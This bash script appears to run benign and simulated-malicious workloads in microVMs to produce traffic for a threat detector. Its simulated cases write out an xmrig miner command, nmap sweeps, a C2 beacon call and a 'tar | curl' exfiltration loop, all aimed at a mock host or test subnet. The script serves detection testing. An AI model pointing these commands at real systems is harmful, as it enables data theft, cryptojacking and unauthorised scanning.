#!/usr/bin/env bash
set -euo pipefail

# Unified real-binary workload runner for Virtax microVMs.
# Dispatches via WORKLOAD env var or $1.
# When WORKLOAD=standby (used for capturing a shared Virtax template Point),
# polls /tmp/shade-workload.env or waits cleanly.
WORKLOAD="${1:-${WORKLOAD:-benign-idle}}"
MOCK_HOST="${MOCK_HOST:-10.64.200.2}"
THREADS="${THREADS:-2}"
MINER_CPU_PCT="${MINER_CPU_PCT:-100}"
C2_INTERVAL="${C2_INTERVAL:-5}"
C2_JITTER="${C2_JITTER:-10}"
SCAN_TARGET="${SCAN_TARGET:-198.51.100.0/24}"

echo "[shade-workload] starting workload=${WORKLOAD} mock_host=${MOCK_HOST} threads=${THREADS}"

case "$WORKLOAD" in
  mock-hub)
    exec python3 /opt/shade-workloads/mock_endpoints.py
    ;;

  standby)
    exec sleep 86400
    ;;

  benign-idle)
    while true; do
      curl -fsS --max-time 3 "http://${MOCK_HOST}:8000/" >/dev/null 2>&1 || true
      sleep $((8 + RANDOM % 10))
    done
    ;;

  benign-web)
    # Serves HTTP on :8080 and generates realistic bursty client traffic against mock-web
    python3 -m http.server 8080 >/dev/null 2>&1 &
    while true; do
      BURST=$((3 + RANDOM % 6))
      for _ in $(seq 1 "$BURST"); do
        curl -fsS --max-time 3 "http://${MOCK_HOST}:8000/?q=$RANDOM" >/dev/null 2>&1 || true
      done
      sleep $((1 + RANDOM % 4))
    done
    ;;

  benign-build)
    # Critical Hard Negative #1: real gcc -O2 multi-file compilation loop with heavy disk I/O + spiky CPU
    cd /opt/shade-workloads/buildproj
    while true; do
      rm -f /tmp/obj_*.o /tmp/buildproj_bin
      for f in unit_*.c; do
        gcc -O2 -c "$f" -o "/tmp/obj_${f%.c}.o" || true
      done
      gcc -O2 main.c /tmp/obj_*.o -lm -o /tmp/buildproj_bin || true
      /tmp/buildproj_bin >/dev/null 2>&1 || true
      sleep 1
    done
    ;;

  benign-ai-cpu)
    # Critical Hard Negative #2: dense multi-threaded matrix inference mimicking llama.cpp CPU loops
    exec /usr/local/bin/shade-ai-cpu "$THREADS"
    ;;

  benign-compress)
    # Hard Negative #3: zstd -12 / gzip + ffmpeg synthetic media transcoding (high CPU + high disk I/O)
    dd if=/dev/urandom of=/tmp/sample.bin bs=1M count=24 2>/dev/null
    while true; do
      zstd -T"${THREADS}" -10 -f /tmp/sample.bin -o /tmp/sample.bin.zst >/dev/null 2>&1 || true
      gzip -c /tmp/sample.bin > /tmp/sample.bin.gz 2>/dev/null || true
      ffmpeg -y -f lavfi -i testsrc=duration=4:size=640x360:rate=24 -c:v libx264 -preset fast /tmp/clip.mp4 >/dev/null 2>&1 || true
      rm -f /tmp/sample.bin.zst /tmp/sample.bin.gz /tmp/clip.mp4
      sleep 1
    done
    ;;

  benign-dev-poller)
    # Hard Negative #4: periodic API/webhook poller (~10s) + file activity (tests C2 false-positive resistance)
    while true; do
      curl -fsS --max-time 3 "http://${MOCK_HOST}:8001/events" >/dev/null 2>&1 || true
      curl -fsS --max-time 3 "http://${MOCK_HOST}:8000/pkg" -o /tmp/pkg.tmp 2>/dev/null || true
      gzip -c /tmp/pkg.tmp > /tmp/pkg.tmp.gz 2>/dev/null || true
      sleep $((9 + RANDOM % 3))
    done
    ;;

  sim-miner)
    # Real open-source xmrig (RandomX) pointed STRICTLY at local mock Stratum server
    if [ -x /usr/local/bin/xmrig ] && [ "${USE_FALLBACK_MINER:-0}" != "1" ]; then
      exec /usr/local/bin/xmrig \
        -o "${MOCK_HOST}:3333" \
        -u shade-mock-wallet \
        -p x \
        -a rx/0 \
        --threads="$THREADS" \
        --cpu-max-threads-hint="$MINER_CPU_PCT" \
        --keepalive \
        --no-color \
        --donate-level=0
    else
      exec /usr/local/bin/shade-sim-miner "$MOCK_HOST" "$THREADS" "$MINER_CPU_PCT"
    fi
    ;;

  sim-scanner)
    # Real nmap TCP connect sweeps pointed STRICTLY at isolated RFC-5737 blackhole subnet
    # Uses kernel TCP stack (-sT) so live-memory Point forks into shade-quarantine continue scanning seamlessly
    SCAN_MODE="${SCAN_MODE:-fast}"
    while true; do
      if [ "$SCAN_MODE" = "stealth" ]; then
        nmap -sT -T3 -n -Pn --max-retries 0 --host-timeout 8s -p 1-400 198.51.100.10-15 >/dev/null 2>&1 || true
      else
        nmap -sT -T5 -n -Pn --min-rate 200 --max-retries 0 --host-timeout 6s -p 1-600 198.51.100.1-10 >/dev/null 2>&1 || true
      fi
      sleep 1
    done
    ;;

  sim-c2-beacon)
    # Jittered periodic C2 callback to local mock C2 + synthetic .invalid NXDOMAIN probes
    exec /usr/local/bin/shade-c2-beacon "$MOCK_HOST" 8443 "$C2_INTERVAL" "$C2_JITTER"
    ;;

  sim-exfil)
    # Real tar | curl bulk outbound streaming from disk to local mock exfil receiver
    mkdir -p /tmp/exfil_src
    if [ ! -f /tmp/exfil_src/data1.bin ]; then
      dd if=/dev/urandom of=/tmp/exfil_src/data1.bin bs=1M count=64 2>/dev/null
    fi
    RATE_LIMIT="${EXFIL_RATE:-8M}"
    while true; do
      tar -cf - /tmp/exfil_src 2>/dev/null | \
        curl -sS --max-time 25 --limit-rate "$RATE_LIMIT" -X POST --data-binary @- "http://${MOCK_HOST}:9999/upload" >/dev/null 2>&1 || true
      sleep 1
    done
    ;;

  *)
    echo "Unknown workload: $WORKLOAD" >&2
    exit 1
    ;;
esac
